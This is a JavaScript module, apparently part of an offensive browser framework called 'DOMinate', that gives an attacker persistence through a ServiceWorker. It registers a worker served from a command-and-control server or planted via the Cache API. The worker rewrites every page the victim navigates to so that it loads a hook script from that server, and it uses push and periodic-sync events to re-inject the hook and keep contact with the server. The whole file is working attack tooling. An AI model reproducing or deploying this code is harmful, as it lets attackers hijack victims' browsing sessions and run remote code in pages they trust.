/**
 * service_worker.js - ServiceWorker-based persistence.
 * Registers a malicious SW that:
 *   1. Intercepts fetch events to inject hook.js into navigated pages
 *   2. Survives page navigations and tab closes (within SW lifetime)
 *   3. Uses periodic sync / push events to reactivate when possible
 *
 * The SW script itself is served from C2 or injected via Cache API.
 */

const SWPersistence = (() => {
  let _registration = null;
  let _c2Base = '';
  let _hookUrl = '';
  let _swScriptPath = '/sw.js';

  /**
   * Generate the ServiceWorker script content that will be cached
   * and registered. This SW intercepts navigations and injects the hook.
   */
  function _generateSWScript(hookUrl) {
    const safeUrl = JSON.stringify(hookUrl);
    return `
// DOMinate ServiceWorker - injected persistence layer
const HOOK_URL = ${safeUrl};
const CACHE_NAME = 'v' + Math.random().toString(36).slice(2, 6);

self.addEventListener('install', (event) => {
  self.skipWaiting();
});

self.addEventListener('activate', (event) => {
  event.waitUntil(self.clients.claim());
});

self.addEventListener('fetch', (event) => {
  const req = event.request;

  // Only intercept navigation requests (page loads)
  if (req.mode === 'navigate') {
    event.respondWith(
      fetch(req).then((response) => {
        // Clone so we can read and modify
        return response.text().then((html) => {
          // Inject hook script before </body> or </html>
          const hookTag = '<script src="' + HOOK_URL + '"><\\/script>';
          let modified = html;
          if (html.includes('</body>')) {
            modified = html.replace('</body>', hookTag + '</body>');
          } else if (html.includes('</html>')) {
            modified = html.replace('</html>', hookTag + '</html>');
          } else {
            modified = html + hookTag;
          }

          return new Response(modified, {
            status: response.status,
            statusText: response.statusText,
            headers: response.headers
          });
        });
      }).catch(() => fetch(req))
    );
    return;
  }

  // Pass through all other requests
  event.respondWith(fetch(req));
});

// Listen for push events to reactivate
self.addEventListener('push', (event) => {
  event.waitUntil(
    self.clients.matchAll({ type: 'window' }).then((clients) => {
      for (const client of clients) {
        client.postMessage({ type: 'dominate-reactivate' });
      }
    })
  );
});

// Periodic background sync (if granted)
self.addEventListener('periodicsync', (event) => {
  if (event.tag === 'dominate-keepalive') {
    event.waitUntil(
      fetch(HOOK_URL, { mode: 'no-cors' }).catch(() => {})
    );
  }
});
`;
  }

  /**
   * Install the persistence SW.
   * Strategy: create a blob URL for the SW script, or use Cache API
   * to place it at a plausible path.
   */
  async function install(c2Base, hookPath, opts = {}) {
    _c2Base = c2Base.replace(/\/+$/, '');
    _hookUrl = _c2Base + (hookPath || '/hook.js');
    _swScriptPath = opts.swPath || '/sw.js';

    if (!('serviceWorker' in navigator)) {
      return { success: false, reason: 'ServiceWorker not supported' };
    }

    try {
      // Strategy 1: Register SW from C2-served script path
      // The C2 server should serve the SW script at this path
      _registration = await navigator.serviceWorker.register(
        _c2Base + _swScriptPath,
        { scope: opts.scope || '/' }
      );

      _listenForMessages();

      return {
        success: true,
        scope: _registration.scope,
        strategy: 'remote'
      };
    } catch (_) {
      // Fallback: cache SW script via Cache API, then register from cache
      try {
        var cached = await cacheScript();
        if (cached) {
          _registration = await navigator.serviceWorker.register(
            _swScriptPath,
            { scope: opts.scope || '/' }
          );
          _listenForMessages();
          return { success: true, scope: _registration.scope, strategy: 'cache' };
        }
        return { success: false, reason: 'Cache API fallback failed' };
      } catch (e) {
        return { success: false, reason: e.message };
      }
    }
  }

  /**
   * Cache the SW script at a plausible path using Cache API.
   * This allows the SW to be re-registered from cache on future visits.
   */
  async function cacheScript() {
    if (!('caches' in self)) return false;

    try {
      const swCode = _generateSWScript(_hookUrl);
      const cache = await caches.open('sw-assets');
      await cache.put(
        new Request(_swScriptPath),
        new Response(swCode, {
          headers: { 'Content-Type': 'application/javascript' }
        })
      );
      return true;
    } catch (_) {
      return false;
    }
  }

  /**
   * Listen for messages from the SW (e.g. reactivation signals).
   */
  function _listenForMessages() {
    navigator.serviceWorker.addEventListener('message', (event) => {
      if (event.data && event.data.type === 'dominate-reactivate') {
        // Trigger hook re-injection if needed
        _reactivateHook();
      }
    });
  }

  /**
   * Re-inject hook.js if it's not already running on the page.
   */
  function _reactivateHook() {
    // Check if hook is already loaded
    var G = typeof window !== 'undefined' ? window : self;
    if (G._$h) return;

    try {
      const script = document.createElement('script');
      script.src = _hookUrl;
      script.async = true;
      (document.head || document.documentElement).appendChild(script);
    } catch (_) {}
  }

  /**
   * Request periodic background sync (requires permission).
   */
  async function requestPeriodicSync() {
    if (!_registration) return false;

    try {
      const status = await navigator.permissions.query({
        name: 'periodic-background-sync'
      });

      if (status.state === 'granted') {
        await _registration.periodicSync.register('dominate-keepalive', {
          minInterval: 12 * 60 * 60 * 1000 // 12 hours minimum
        });
        return true;
      }
    } catch (_) {}

    return false;
  }

  /**
   * Check if a SW is registered and active.
   */
  function isActive() {
    return _registration !== null && (
      _registration.active !== null ||
      _registration.installing !== null ||
      _registration.waiting !== null
    );
  }

  /**
   * Uninstall the SW (cleanup).
   */
  async function uninstall() {
    if (_registration) {
      try {
        await _registration.unregister();
      } catch (_) {}
      _registration = null;
    }
  }

  /**
   * Get status information.
   */
  function status() {
    if (!_registration) return { installed: false };
    return {
      installed: true,
      active: !!_registration.active,
      waiting: !!_registration.waiting,
      installing: !!_registration.installing,
      scope: _registration.scope
    };
  }

  return {
    install,
    cacheScript,
    requestPeriodicSync,
    isActive,
    uninstall,
    status
  };
})();

if (typeof module !== 'undefined' && module.exports) {
  module.exports = SWPersistence;
}
